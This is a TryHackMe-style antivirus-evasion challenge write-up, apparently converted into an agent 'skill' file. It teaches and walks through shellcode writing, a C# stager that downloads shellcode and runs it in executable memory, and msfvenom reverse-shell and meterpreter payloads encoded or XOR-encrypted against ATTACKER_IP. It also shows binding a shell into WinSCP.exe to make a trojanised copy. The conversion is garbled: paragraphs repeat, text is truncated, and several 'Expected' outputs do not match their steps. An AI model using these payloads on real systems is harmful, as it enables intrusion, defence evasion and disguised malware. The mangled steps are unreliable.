---
id: challenge-av-evasion-shellcode-b46b6a
name: AV Evasion Shellcode
description: In this challenge, we prepared a Windows machine with a web application to let you upload your payloads. Once uploaded, the payloads will be checked by an AV and executed if found to be clean of malware. The main goal of this challenge is to evade Antivirus software installed on the VM and capture the flag in the file system. Feel free to try all of the techniques discussed throughout the room by uploading them to http://MACHINE_IP/. Points to remember: Try to combine the techniques discussed in this room. The website supports EXE files only. Once the AV scans the uploaded file and no maliciou
category: web
triggers: [av evasion shellcode, general, unknown, evasion, shellcode]
tools: [nmap, netcat, python, objdump, strings, file, openssl]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-907e88833ff4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# AV Evasion Shellcode

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-907e88833ff4.json` (`TECH-DA7ECDB89B58D5E2`)
**Source validation:** `imported`

## When to use

- AV Evasion Shellcode
- general
- Unknown

## Steps

### 1. Introduction to Shellcode

Shellcode is a set of crafted machine code instructions that tell the vulnerable program to run additional functions and, in most cases, provide access to a system shell or create a reverse command shell. Once the shellcode is injected into a process and executed by the vulnerable software or program, it modifies the code run flow to update registers and functions of the program to execute the attacker's code. It is generally written in Assembly language and translated into hexadecimal opcodes ( Documented artifact: global _start section .text _start: jmp MESSAGE ; 1) let's jump to MESSAGE GOBACK: mov rax, 0x1 mov rdi, 0x1 pop rsi ; 3) we are popping into `rsi`; now we have the ; address of "THM, Rocks!\r\n" mov rdx, 0xd syscall mov rax, 0x3c mov rdi, 0x0 syscall MESSAGE: call GOBACK ; 2) we are going back, since we used `call`, that means ; the return address, which is, in this case, the address ; of "THM, Rocks!\r\n", is pushed into the stack. db "THM, Rocks!", 0dh, 0ah

**Expected:** user@AttackBox$ gcc -g -Wall -z execstack thm.c -o thmx user@AttackBox$ ./thmx THM,Rocks!

### 2. Introduction to Shellcode (command 2)

Shellcode is a set of crafted machine code instructions that tell the vulnerable program to run additional functions and, in most cases, provide access to a system shell or create a reverse command shell. Once the shellcode is injected into a process and executed by the vulnerable software or program, it modifies the code run flow to update registers and functions of the program to execute the attacker's code. It is generally written in Assembly language and translated into hexadecimal opcodes ( Documented artifact: Assembler and link our code user@AttackBox$ nasm -f elf64 thm.asm user@AttackBox$ ld thm.o -o thm user@AttackBox$ ./thm THM,Rocks!

**Expected:** user@AttackBox$ gcc -g -Wall -z execstack thm.c -o thmx user@AttackBox$ ./thmx THM,Rocks!

### 3. Introduction to Shellcode (command 3)

Shellcode is a set of crafted machine code instructions that tell the vulnerable program to run additional functions and, in most cases, provide access to a system shell or create a reverse command shell. Once the shellcode is injected into a process and executed by the vulnerable software or program, it modifies the code run flow to update registers and functions of the program to execute the attacker's code. It is generally written in Assembly language and translated into hexadecimal opcodes ( Documented artifact: ┌──(kali㉿kali)-[~] └─$ mkdir asm ┌──(kali㉿kali)-[~] └─$ cd asm ┌──(kali㉿kali)-[~/asm] └─$ nano thm.asm ┌──(kali㉿kali)-[~/asm] └─$ nasm -f elf64 thm.asm ┌──(kali㉿kali)-[~/asm] └─$ ld thm.o -o thm ┌──(kali㉿kali)-[~/asm] └─$ ls thm thm.asm thm.o ┌──(kali㉿kali)-[~/asm] └─$ ./thm THM, Rocks!

**Expected:** user@AttackBox$ gcc -g -Wall -z execstack thm.c -o thmx user@AttackBox$ ./thmx THM,Rocks!

### 4. Staged Payloads

In our goal to bypass the AV, we will find two main approaches to delivering the final shellcode to a victim. Depending on the method, you will find payloads are usually categorized as staged or stageless payloads. In this task, we will look at the differences in both approaches and the advantages of each method. Stageless Payloads A stageless payload embeds the final shellcode directly into itself. Think of it as a packaged app that executes the shellcode in a single-step process. In previous t

```bash
//https://docs.microsoft.com/en-us/windows/desktop/api/memoryapi/nf-memoryapi-virtualalloc
[DllImport("kernel32")]
private static extern UInt32 VirtualAlloc(UInt32 lpStartAddr, UInt32 size, UInt32 flAllocationType, UInt32 flProtect);

//https://docs.microsoft.com/en-us/windows/desktop/api/processthreadsapi/nf-processthreadsapi-createthread
[DllImport("kernel32")]
private static extern IntPtr CreateThread(UInt32 lpThreadAttributes, UInt32 dwStackSize, UInt32 lpStartAddress, IntPtr param, UInt32 dwCreationFlags, ref UInt32 lpThreadId);

//https://docs.microsoft.com/en-us/windows/desktop/api/synchapi/nf-synchapi-waitforsingleobject
[DllImport("kernel32")]
private static extern UInt32 WaitForSingleObject(IntPtr hHandle, UInt32 dwMilliseconds);
```

**Expected:** using System; using System.Net; using System.Text; using System.Configuration.Install; using System.Runtime.InteropServices; using System.Security.Cryptography.X509Certificates; public class Program { //https://docs.microsoft.com/en-us/windows/desktop/api/memoryapi/nf-memoryapi-virtualalloc [DllImport("kernel32")] private static extern UInt32 VirtualAlloc(UInt32 lpStartAddr, UInt32 size, UInt32 flAllocationType, UInt32 flProtect); //https://docs.microsoft.com/en-us/windows/desktop/api/processthr

### 5. Staged Payloads (command 2)

In our goal to bypass the AV, we will find two main approaches to delivering the final shellcode to a victim. Depending on the method, you will find payloads are usually categorized as staged or stageless payloads. In this task, we will look at the differences in both approaches and the advantages of each method. Stageless Payloads A stageless payload embeds the final shellcode directly into itself. Think of it as a packaged app that executes the shellcode in a single-step process. In previous t Documented artifact: WebClient wc = new WebClient(); ServicePointManager.ServerCertificateValidationCallback = delegate { return true; }; ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12; byte[] shellcode = wc.DownloadData(url);

**Expected:** using System; using System.Net; using System.Text; using System.Configuration.Install; using System.Runtime.InteropServices; using System.Security.Cryptography.X509Certificates; public class Program { //https://docs.microsoft.com/en-us/windows/desktop/api/memoryapi/nf-memoryapi-virtualalloc [DllImport("kernel32")] private static extern UInt32 VirtualAlloc(UInt32 lpStartAddr, UInt32 size, UInt32 flAllocationType, UInt32 flProtect); //https://docs.microsoft.com/en-us/windows/desktop/api/processthr

### 6. Staged Payloads (command 3)

In our goal to bypass the AV, we will find two main approaches to delivering the final shellcode to a victim. Depending on the method, you will find payloads are usually categorized as staged or stageless payloads. In this task, we will look at the differences in both approaches and the advantages of each method. Stageless Payloads A stageless payload embeds the final shellcode directly into itself. Think of it as a packaged app that executes the shellcode in a single-step process. In previous t Documented artifact: UInt32 codeAddr = VirtualAlloc(0, (UInt32)shellcode.Length, MEM_COMMIT, PAGE_EXECUTE_READWRITE); Marshal.Copy(shellcode, 0, (IntPtr)(codeAddr), shellcode.Length);

**Expected:** using System; using System.Net; using System.Text; using System.Configuration.Install; using System.Runtime.InteropServices; using System.Security.Cryptography.X509Certificates; public class Program { //https://docs.microsoft.com/en-us/windows/desktop/api/memoryapi/nf-memoryapi-virtualalloc [DllImport("kernel32")] private static extern UInt32 VirtualAlloc(UInt32 lpStartAddr, UInt32 size, UInt32 flAllocationType, UInt32 flProtect); //https://docs.microsoft.com/en-us/windows/desktop/api/processthr

### 7. Shellcode Encoding and Encryption

Encode using MSFVenom Public Tools such as Metasploit provide encoding and encryption features. However, AV vendors are aware of the way these tools build their payloads and take measures to detect them. If you try using such features out of the box, chances are your payload will be detected as soon as the file touches the victim's disk. Let's generate a simple payload with this method to prove that point. First of all, you can list all of the encoders available to msfvenom with the following co Documented artifact: Listing Encoders within the Metasploit Framework user@AttackBox$ msfvenom --list encoders | grep excellent cmd/powershell_base64 excellent Powershell Base64 Command Encoder x86/shikata_ga_nai excellent Polymorphic XOR Additive Feedback Encoder

**Expected:** user@AttackBox$ msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=7788 -f exe --encrypt xor --encrypt-key "MyZekr3tKey***" -o xored-revshell.exe [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x64 from the payload No encoder specified, outputting raw payload Payload size: 510 bytes Final size of exe file: 7168 bytes Saved as: xored-revshell.exe ... using System; using System.Net; using System.Text;

### 8. Shellcode Encoding and Encryption (command 2)

Encode using MSFVenom Public Tools such as Metasploit provide encoding and encryption features. However, AV vendors are aware of the way these tools build their payloads and take measures to detect them. If you try using such features out of the box, chances are your payload will be detected as soon as the file touches the victim's disk. Let's generate a simple payload with this method to prove that point. First of all, you can list all of the encoders available to msfvenom with the following co Documented artifact: Encoding using the Metasploit Framework (Shikata_ga_nai) user@AttackBox$ msfvenom -a x86 --platform Windows LHOST=ATTACKER_IP LPORT=443 -p windows/shell_reverse_tcp -e x86/shikata_ga_nai -b '\x00' -i 3 -f csharp Found 1 compatible encoders Attempting to encode payload with 3 iterations of x86/shikata_ga_nai x86/shikata_ga_nai succeeded with size 368 (iteration=0) x86/shikata_ga_nai succeeded with size 395 (iteration=1) x86/shikata_ga_nai succeeded with size 422 (iteration=2

**Expected:** user@AttackBox$ msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=7788 -f exe --encrypt xor --encrypt-key "MyZekr3tKey***" -o xored-revshell.exe [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x64 from the payload No encoder specified, outputting raw payload Payload size: 510 bytes Final size of exe file: 7168 bytes Saved as: xored-revshell.exe ... using System; using System.Net; using System.Text;

### 9. Shellcode Encoding and Encryption (command 3)

Encode using MSFVenom Public Tools such as Metasploit provide encoding and encryption features. However, AV vendors are aware of the way these tools build their payloads and take measures to detect them. If you try using such features out of the box, chances are your payload will be detected as soon as the file touches the victim's disk. Let's generate a simple payload with this method to prove that point. First of all, you can list all of the encoders available to msfvenom with the following co Documented artifact: ┌──(kali㉿kali)-[~/asm] └─$ msfvenom -a x86 --platform Windows LHOST={target_ip} LPORT=443 -p windows/shell_reverse_tcp -e x86/shikata_ga_nai -b '\x00' -i 3 -f csharp Found 1 compatible encoders Attempting to encode payload with 3 iterations of x86/shikata_ga_nai x86/shikata_ga_nai succeeded with size 351 (iteration=0) x86/shikata_ga_nai succeeded with size 378 (iteration=1) x86/shikata_ga_nai succeeded with size 405 (iteration=2) x86/shikata_ga_nai chosen with final size 40

**Expected:** user@AttackBox$ msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=7788 -f exe --encrypt xor --encrypt-key "MyZekr3tKey***" -o xored-revshell.exe [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x64 from the payload No encoder specified, outputting raw payload Payload size: 510 bytes Final size of exe file: 7168 bytes Saved as: xored-revshell.exe ... using System; using System.Net; using System.Text;

### 10. Packers

Another method to defeat disk-based AV detection is to use a packer. Packers are pieces of software that take a program as input and transform it so that its structure looks different, but their functionality remains exactly the same. Packers do this with two main goals in mind: Compress the program so that it takes up less space. Protect the program from reverse engineering in general. Packers are commonly used by software developers who would like to protect their software from being reverse e Documented artifact: Command Prompt C:\> msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=7478 -f csharp

**Expected:** using System; using System.Net; using System.Text; using System.Configuration.Install; using System.Runtime.InteropServices; using System.Security.Cryptography.X509Certificates; public class Program { [DllImport("kernel32")] private static extern UInt32 VirtualAlloc(UInt32 lpStartAddr, UInt32 size, UInt32 flAllocationType, UInt32 flProtect); [DllImport("kernel32")] private static extern IntPtr CreateThread(UInt32 lpThreadAttributes, UInt32 dwStackSize, UInt32 lpStartAddress, IntPtr param, UInt32

### 11. Packers (command 2)

Another method to defeat disk-based AV detection is to use a packer. Packers are pieces of software that take a program as input and transform it so that its structure looks different, but their functionality remains exactly the same. Packers do this with two main goals in mind: Compress the program so that it takes up less space. Protect the program from reverse engineering in general. Packers are commonly used by software developers who would like to protect their software from being reverse e Documented artifact: Command Prompt C:\> csc UnEncStagelessPayload.cs

**Expected:** using System; using System.Net; using System.Text; using System.Configuration.Install; using System.Runtime.InteropServices; using System.Security.Cryptography.X509Certificates; public class Program { [DllImport("kernel32")] private static extern UInt32 VirtualAlloc(UInt32 lpStartAddr, UInt32 size, UInt32 flAllocationType, UInt32 flProtect); [DllImport("kernel32")] private static extern IntPtr CreateThread(UInt32 lpThreadAttributes, UInt32 dwStackSize, UInt32 lpStartAddress, IntPtr param, UInt32

### 12. Binders

While not an AV bypass method, binders are also important when designing a malicious payload to be distributed to end users. A binder is a program that merges two (or more) executables into a single one. It is often used when you want to distribute your payload hidden inside another known program to fool users into believing they are executing a different program. While every single binder might work slightly differently, they will basically add the code of your shellcode inside the legitimate p Documented artifact: AttackBox C:\> msfvenom -x WinSCP.exe -k -p windows/shell_reverse_tcp lhost=ATTACKER_IP lport=7779 -f exe -o WinSCP-evil.exe

**Expected:** ┌──(kali㉿kali)-[~] └─$ python3 /usr/share/doc/python3-impacket/examples/smbserver.py -smb2support -username thm -password Password321 public share Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation C:\Tools\WinSCP>copy "C:\Tools\WinSCP\WinSCP.exe" \\{target_ip}\public\ 1 file(s) copied. ──(kali㉿kali)-[~/asm] └─$ msfvenom -x WinSCP.exe -k -p windows/shell_reverse_tcp lhost={target_ip} lport=7779 -f exe -o WinSCP-evil.exe [-] No platform was selected, choosing Msf::Module::Platform::Windows 

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
